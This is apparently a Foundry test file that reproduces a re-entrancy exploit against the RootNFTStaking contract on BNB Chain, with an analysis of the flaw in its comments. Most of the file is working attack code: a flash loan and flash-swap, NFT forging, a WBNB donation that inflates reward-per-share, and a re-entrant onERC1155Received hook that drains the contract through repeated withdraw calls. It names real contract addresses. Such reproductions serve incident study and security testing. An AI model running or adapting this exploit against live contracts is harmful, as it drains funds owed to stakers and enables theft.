// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : 7.355 WBNB (~3.3K USD), the whole WBNB balance of RootNFTStaking (rewards owed to NFT stakers)
// Attacker : https://bscscan.com/address/0xdcd0abd3daac6399f2eba94260f907072e338087
// Attack Contract : https://bscscan.com/address/0xf41e463d7b7263016aed70dc0f9054d3504c2acd
// Vulnerable Contract : https://bscscan.com/address/0x9b64414532837ce2a72c19e4f7dfdab8d234bec2
// Attack Tx : https://bscscan.com/tx/0x7c4aba9e3cb08aa6e82da79d990490bdd2be2213360dee5c40be558160e7f522

// @Info
// Vulnerable Contract Code : https://bscscan.com/address/0x9b64414532837ce2a72c19e4f7dfdab8d234bec2#code (RootNFTStaking)
// Victim : https://bscscan.com/address/0x9b64414532837ce2a72c19e4f7dfdab8d234bec2 (stakers of the ROOT NFTs)

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133222287130415203
//
// RootNFTStaking (verified) pays WBNB to stakers of ERC-1155 NFTs. Two things in it combine.
// (1) updatePool() counts every WBNB that arrives in the contract as new reward
//     (totalReward += rewardToken.balanceOf(this) - lastRewardBalance) and adds the pool's share of it to
//     accRewardPerShare, so anyone can raise accRewardPerShare by sending WBNB to the contract.
// (2) withdraw() pays pending = amountStaked * accRewardPerShare / 1e12 - rewardDebt, then lowers amountStaked and
//     calls nftToken.safeTransferFrom(this, msg.sender, ...), and only after that call writes
//     user.rewardDebt = amountStaked * accRewardPerShare / 1e12. The ERC-1155 transfer calls the receiver's
//     onERC1155Received, so the receiver can call withdraw() again while rewardDebt is still the old value and is paid
//     the pending reward again (one NFT less each time).
// The attacker gets NFTs for one transaction: it flash-swaps SHARFT from the SHARFT/WBNB pair and forges them into 40
// NFTs of art 170 (SHARFT is unverified; selector 0x2d3ca4e8 burns SHARFT for NFTs, 0xc9d7f61f gives SHARFT back).
// It stakes the 40 NFTs, sends 230 WBNB to the staking contract, and calls withdraw(pool, 1). One honest withdraw
// returns only 40/107 of the pool's 250/1750 share of the 230 WBNB (12.28 WBNB); the re-entered withdraws repeat that
// payment with 39, 38, ... NFTs until the contract's WBNB is gone: the 230 WBNB sent in plus the 7.355 WBNB that was
// there. The NFTs go back to SHARFT and the pair is repaid.
// No market price is read: the value the attacker inflates is the contract's own reward-per-share, and the loss
// comes from claiming it repeatedly through the re-entrancy.
// The WBNB sent in is not copied from the attack: it is found from the pool's state as an amount for which the
// repeated claims add up to the contract's whole balance (the attack's 230 WBNB is close to the smallest such
// amount). The WBNB comes from the same PancakeSwap V3 flash loan the attack used (USDT/WBNB 0.01% pool; the attack
// borrowed 231 WBNB and paid a fee of 0.0231 WBNB).
// testExploit: the full sequence.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IERC1155 {
    function balanceOf(address, uint256) external view returns (uint256);
    function setApprovalForAll(address, bool) external;
}

interface IShard is IERC20 {
    function artId() external view returns (uint256);
    function feeRate() external view returns (uint256);
}

interface IStaking {
    function poolInfoCount() external view returns (uint256);
    function poolInfo(uint256) external view returns (uint256 artId, uint256 allocationPoints, uint256, uint256);
    function userInfo(uint256, address) external view returns (uint256 amountStaked, uint256 rewardDebt);
    function totalAllocationPoints() external view returns (uint256);
    function deposit(uint256 poolId, uint256 amount) external;
    function withdraw(uint256 poolId, uint256 amount) external;
    function updatePool(uint256 poolId) external;
}

interface IPair {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
}

interface IPancakeV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IRouter {
    function getAmountOut(uint256, uint256, uint256) external pure returns (uint256);
}

contract RootNFTStaking_exp is BaseTestWithBalanceLog {
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IStaking constant STAKING = IStaking(0x9B64414532837CE2A72c19e4F7DfDaB8d234BEC2);
    IERC1155 constant NFT = IERC1155(0x7Ac8bF2a85F3f6a108c99C783c2229Abd75cC9cf);
    IShard constant SHARFT = IShard(0x8AB5DBC7A52ba9695e9e84f858E3aa8964b11E5c);
    IPair constant PAIR = IPair(0x681026Cb67022C5f3ADca0f4fF68aAd36f1976e9); // token0 = SHARFT, token1 = WBNB
    IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IPancakeV3Pool constant FLASH_POOL = IPancakeV3Pool(0x172fcD41E0913e95784454622d1c3724f546f849); // USDT/WBNB 0.01%, token1 = WBNB
    uint256 constant NFTS = 40; // staked in the attack (SHARFT holds 76 of art 170)
    uint256 constant SHARFT_BUY = 0.32 ether; // WBNB spent on SHARFT for forge fees and transfer taxes (attack: 0.3107)

    uint256 poolId;
    uint256 artId;
    uint256 donation;

    function setUp() public {
        vm.createSelectFork("bsc", 139_373_439 - 1);
        fundingToken = address(WBNB);
        vm.label(address(WBNB), "WBNB");
        vm.label(address(STAKING), "RootNFTStaking");
        vm.label(address(NFT), "ROOT NFT");
        vm.label(address(SHARFT), "SHARFT");
        vm.label(address(PAIR), "SHARFT/WBNB pair");
        vm.label(address(FLASH_POOL), "PancakeV3 USDT/WBNB pool");
        NFT.setApprovalForAll(address(STAKING), true);
        NFT.setApprovalForAll(address(SHARFT), true);
        artId = SHARFT.artId();
        while (true) {
            (uint256 id,,,) = STAKING.poolInfo(poolId);
            if (id == artId) break;
            poolId++;
        }
    }

    function testExploit() public balanceLog {
        uint256 stakingWbnb = WBNB.balanceOf(address(STAKING));
        int256 net = run();
        assertEq(WBNB.balanceOf(address(STAKING)), 0);
        assertGt(net, int256(stakingWbnb * 9 / 10));
    }

    function run() internal returns (int256 net) {
        uint256 stakingWbnb = WBNB.balanceOf(address(STAKING));
        donation = donationFor(stakingWbnb);
        uint256 wbnbStart = WBNB.balanceOf(address(this));
        FLASH_POOL.flash(address(this), 0, donation + SHARFT_BUY, "");

        net = int256(WBNB.balanceOf(address(this))) - int256(wbnbStart);
        emit log_named_decimal_uint("WBNB sent to the staking contract", donation, 18);
        emit log_named_decimal_uint("staking contract WBNB before", stakingWbnb, 18);
        emit log_named_decimal_uint("staking contract WBNB after", WBNB.balanceOf(address(STAKING)), 18);
        emit log_named_decimal_int("attacker net WBNB", net, 18);
        emit log_named_decimal_uint("attacker SHARFT left", SHARFT.balanceOf(address(this)), 18);
    }

    function pancakeV3FlashCallback(uint256, uint256 fee1, bytes calldata) external {
        require(msg.sender == address(FLASH_POOL));

        // 1. Buy some SHARFT to cover what the round trip through the NFTs costs.
        (uint256 r0, uint256 r1,) = PAIR.getReserves();
        WBNB.transfer(address(PAIR), SHARFT_BUY);
        PAIR.swap(ROUTER.getAmountOut(SHARFT_BUY, r1, r0), 0, address(this), "");

        // 2. Flash-swap the rest of the SHARFT that forging NFTS costs; the work happens in pancakeCall.
        uint256 short = NFTS * forgeCost() - SHARFT.balanceOf(address(this));
        PAIR.swap(grossUp(short), 0, address(this), "1");

        WBNB.transfer(address(FLASH_POOL), donation + SHARFT_BUY + fee1);
    }

    function pancakeCall(address, uint256 borrowed, uint256, bytes calldata) external {
        require(msg.sender == address(PAIR));
        shard(0x2d3ca4e8); // SHARFT -> NFTs
        STAKING.deposit(poolId, NFTS);
        WBNB.transfer(address(STAKING), donation);
        STAKING.withdraw(poolId, 1);
        (uint256 staked,) = STAKING.userInfo(poolId, address(this));
        if (staked != 0) STAKING.withdraw(poolId, staked);
        shard(0xc9d7f61f); // NFTs -> SHARFT
        SHARFT.transfer(address(PAIR), grossUp(borrowed * 10000 / 9975 + 1));
    }

    // Called by the NFT in the middle of RootNFTStaking.withdraw(), before rewardDebt is written. The next withdraw
    // is paid amountStaked * accRewardPerShare / 1e12 - (stale) rewardDebt, so re-enter while that is positive.
    function onERC1155Received(address, address from, uint256, uint256, bytes calldata) external returns (bytes4) {
        if (msg.sender == address(NFT) && from == address(STAKING)) {
            (uint256 staked, uint256 debt) = STAKING.userInfo(poolId, address(this));
            (,,, uint256 acc) = STAKING.poolInfo(poolId);
            if (staked * acc / 1e12 > debt && WBNB.balanceOf(address(STAKING)) != 0) STAKING.withdraw(poolId, 1);
        }
        return this.onERC1155Received.selector;
    }

    // WBNB to send in so that the repeated claims add up to the WBNB sent in plus what the contract already holds.
    // Found from the pool's state by raising the amount in 10% steps until the claims cover it.
    function donationFor(uint256 stakingWbnb) internal returns (uint256 d) {
        STAKING.updatePool(poolId);
        (, uint256 alloc,, uint256 acc) = STAKING.poolInfo(poolId);
        uint256 total = STAKING.totalAllocationPoints();
        uint256 supply = NFT.balanceOf(address(STAKING), artId) + NFTS;
        uint256 debt = NFTS * acc / 1e12;
        for (d = stakingWbnb; d < 100 * stakingWbnb; d = d * 11 / 10) {
            uint256 accAfter = acc + d * alloc / total * 1e12 / supply;
            uint256 claims;
            for (uint256 k = NFTS; k != 0 && k * accAfter / 1e12 > debt; k--) {
                claims += k * accAfter / 1e12 - debt;
            }
            if (claims >= d + stakingWbnb) return d;
        }
        revert("too few NFTs");
    }

    function forgeCost() internal view returns (uint256) {
        (bool ok, bytes memory ret) = address(SHARFT).staticcall(abi.encodeWithSelector(0xf3dd0adc));
        require(ok);
        return abi.decode(ret, (uint256));
    }

    function shard(bytes4 selector) internal {
        (bool ok,) = address(SHARFT).call(abi.encodeWithSelector(selector, NFTS));
        require(ok, "SHARFT call failed");
    }

    // Amount to send so that `net` arrives after SHARFT's transfer tax.
    function grossUp(uint256 net) internal view returns (uint256) {
        return net * 10000 / (10000 - SHARFT.feeRate()) + 1;
    }
}
